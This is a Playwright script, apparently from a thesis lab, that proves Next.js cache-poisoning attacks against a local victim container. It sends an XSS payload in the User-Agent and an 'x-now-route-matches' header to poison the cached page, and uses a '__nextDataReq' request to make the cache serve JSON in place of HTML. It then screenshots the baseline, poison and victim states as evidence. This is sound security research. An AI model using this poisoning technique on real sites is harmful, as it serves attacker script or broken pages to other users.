import { createHash } from 'node:crypto';
import { mkdir, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';
import { chromium } from '@playwright/test';

// Parameterized browser proof + evidence capture. One run = one SCENARIO
// (xss | dos) and produces a three-moment screenshot story for the thesis:
//   baseline.png → the clean route before any attack
//   poison.png   → the attacker's crafted request that seeds the cache
//   victim.png   → a clean request AFTER poisoning, now serving poisoned content
// The XSS scenario's verdict (browserExecuted) is what the M3 gate reads; the
// DoS scenario is screenshot-only (the gate's DoS verdict comes from the host
// HTTP runner), so its verdict field is informational.

const baseUrl = process.env.BASE_URL || 'http://victim:3000';
const nextVersion = process.env.NEXT_VERSION || 'unknown';
const scenarioKey = process.env.SCENARIO || 'xss';
const evidenceRoot = resolve(process.env.EVIDENCE_ROOT || '/evidence');
const maxAttempts = Number(process.env.MAX_ATTEMPTS || 5);
const payload = '<img src=x onerror="document.documentElement.dataset.lab07Xss=\'executed\'">';

const scenarios = {
    xss: {
        route: '/xss',
        baselineUserAgent: 'LAB07-XSS-BROWSER-BASELINE',
        victimUserAgent: 'CLEAN-VICTIM',
        readFlag: true,
        poison: { path: '/xss', userAgent: payload, headers: { 'x-now-route-matches': '1' } },
        verdictField: 'browserExecuted',
        // Execution proven only when the clean victim page carries the payload and
        // ran it (DOM flag), and its bytes match the attacker's poison response.
        verdict: ({ poison, victim }) => Boolean(
            victim.domFlag === 'executed' &&
            victim.containsPayload &&
            poison.digest === victim.digest
        )
    },
    dos: {
        route: '/dos',
        baselineUserAgent: 'LAB07-DOS-BROWSER-BASELINE',
        victimUserAgent: 'CLEAN-VICTIM',
        readFlag: false,
        poison: { path: '/dos?__nextDataReq=1', userAgent: 'ATTACKER', headers: { 'x-now-route-matches': '1', 'x-lab-marker': 'POISON-001' } },
        verdictField: 'dosReplayVisible',
        // Impact is a representation swap: clean /dos should be an HTML page, but
        // after poisoning the victim receives the JSON data representation.
        verdict: ({ baseline, victim }) => baseline.representation === 'HTML' && victim.representation === 'JSON'
    }
};

const scenario = scenarios[scenarioKey];
if (!scenario) {
    console.error(`Unknown SCENARIO "${scenarioKey}"; expected one of: ${Object.keys(scenarios).join(', ')}`);
    process.exit(64);
}

const evidenceDirectory = join(evidenceRoot, `${scenarioKey}-browser-${nextVersion}`);

function representationOf(body) {
    if (/<!doctype html|<html/i.test(body)) return 'HTML';
    if (body.includes('"pageProps"') || body.includes('__N_SSP')) return 'JSON';
    return 'OTHER';
}

function extractRenderId(body) {
    const htmlMatch = body.match(/<dd id="render-id">([^<]+)<\/dd>/);
    if (htmlMatch) return htmlMatch[1];

    try {
        return JSON.parse(body)?.pageProps?.renderId ?? null;
    } catch {
        return null;
    }
}

function publicRecord(response, body, domFlag) {
    return {
        status: response.status(),
        contentType: response.headers()['content-type'] || null,
        cacheControl: response.headers()['cache-control'] || null,
        nextjsCache: response.headers()['x-nextjs-cache'] || null,
        digest: createHash('sha256').update(body).digest('hex'),
        renderId: extractRenderId(body),
        representation: representationOf(body),
        containsPayload: body.includes(payload),
        domFlag
    };
}

// Navigate one phase in its own context (so User-Agent and attack headers vary
// per request), screenshot it, and return a sanitized record.
async function capture(browser, { path, userAgent, headers = {}, readFlag = false }, screenshotName) {
    const context = await browser.newContext({ userAgent, extraHTTPHeaders: headers });
    const page = await context.newPage();
    try {
        const response = await page.goto(`${baseUrl}${path}`, { waitUntil: 'domcontentloaded', timeout: 15_000 });
        if (!response) throw new Error(`no response navigating ${path}`);
        const body = await response.text();
        let domFlag = null;
        if (readFlag) {
            await page.waitForTimeout(250);
            domFlag = await page.evaluate(() => document.documentElement.dataset.lab07Xss || null);
        }
        await page.screenshot({ path: join(evidenceDirectory, screenshotName), fullPage: true });
        return publicRecord(response, body, domFlag);
    } finally {
        await context.close();
    }
}

await mkdir(evidenceDirectory, { recursive: true });

const browser = await chromium.launch();
let baseline;
let poison;
let victim;
let passed = false;
let attemptsUsed = 0;

try {
    // Baseline is the pre-attack state; capture it once before poisoning.
    baseline = await capture(browser, { path: scenario.route, userAgent: scenario.baselineUserAgent }, 'baseline.png');

    // Poison seeds the cache (s-maxage=1), so re-poison and re-check the victim
    // each attempt to win the short freshness window. Screenshots overwrite so
    // the final trio reflects the decisive (passing, or last) attempt.
    for (let attempt = 1; attempt <= maxAttempts; attempt += 1) {
        attemptsUsed = attempt;
        poison = await capture(browser, { ...scenario.poison }, 'poison.png');
        victim = await capture(browser, { path: scenario.route, userAgent: scenario.victimUserAgent, readFlag: scenario.readFlag }, 'victim.png');
        passed = scenario.verdict({ baseline, poison, victim });
        if (passed) break;
    }
} finally {
    await browser.close();
}

const summary = {
    scenario: scenarioKey,
    baseUrl,
    nextVersion,
    runnerNodeVersion: process.version,
    playwrightVersion: '1.61.1',
    image: 'mcr.microsoft.com/playwright:v1.61.1-noble',
    timestamp: new Date().toISOString(),
    route: scenario.route,
    payload,
    maxAttempts,
    attemptsUsed,
    branch: passed ? 'A' : 'B',
    passed,
    [scenario.verdictField]: passed,
    domFlag: victim?.domFlag ?? null,
    screenshots: { baseline: 'baseline.png', poison: 'poison.png', victim: 'victim.png' },
    records: { baseline, poison, victim }
};

await writeFile(join(evidenceDirectory, 'summary.json'), `${JSON.stringify(summary, null, 2)}\n`);
console.log(JSON.stringify(summary, null, 2));

if (!passed) {
    console.error(`${scenarioKey}-browser: no replay observed (branch B). Screenshots saved as negative evidence.`);
    process.exit(1);
}

console.log(`${scenarioKey}-browser PASS: baseline/poison/victim captured; clean victim shows poisoned content.`);
